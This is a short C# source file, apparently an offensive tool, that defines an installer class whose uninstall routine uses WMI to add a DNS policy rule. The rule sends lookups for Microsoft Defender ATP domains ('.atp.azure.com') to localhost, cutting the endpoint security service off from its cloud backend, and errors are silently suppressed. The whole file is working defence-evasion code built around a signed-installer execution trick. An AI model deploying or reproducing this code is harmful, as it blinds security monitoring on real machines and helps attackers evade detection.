// NrptPoisonerWMI.cs
using System;
using System.Configuration.Install;
using System.Management;

[System.ComponentModel.RunInstaller(true)]
public class NrptPoisonerWMI : Installer
{
    public override void Uninstall(System.Collections.IDictionary savedState)
    {
        try
        {
            // Use WMI to invoke the NRPT rule addition
            ManagementClass nrptClass = new ManagementClass(
                @"root\Microsoft\Windows\DNS", 
                "PS_DnsClientNrptRule", 
                null);
            
            ManagementBaseObject inParams = nrptClass.GetMethodParameters("Add");
            inParams["Namespace"] = new string[] { ".atp.azure.com" };
            inParams["NameServers"] = new string[] { "127.0.0.1" };
            
            nrptClass.InvokeMethod("Add", inParams, null);
        }
        catch { }
    }
}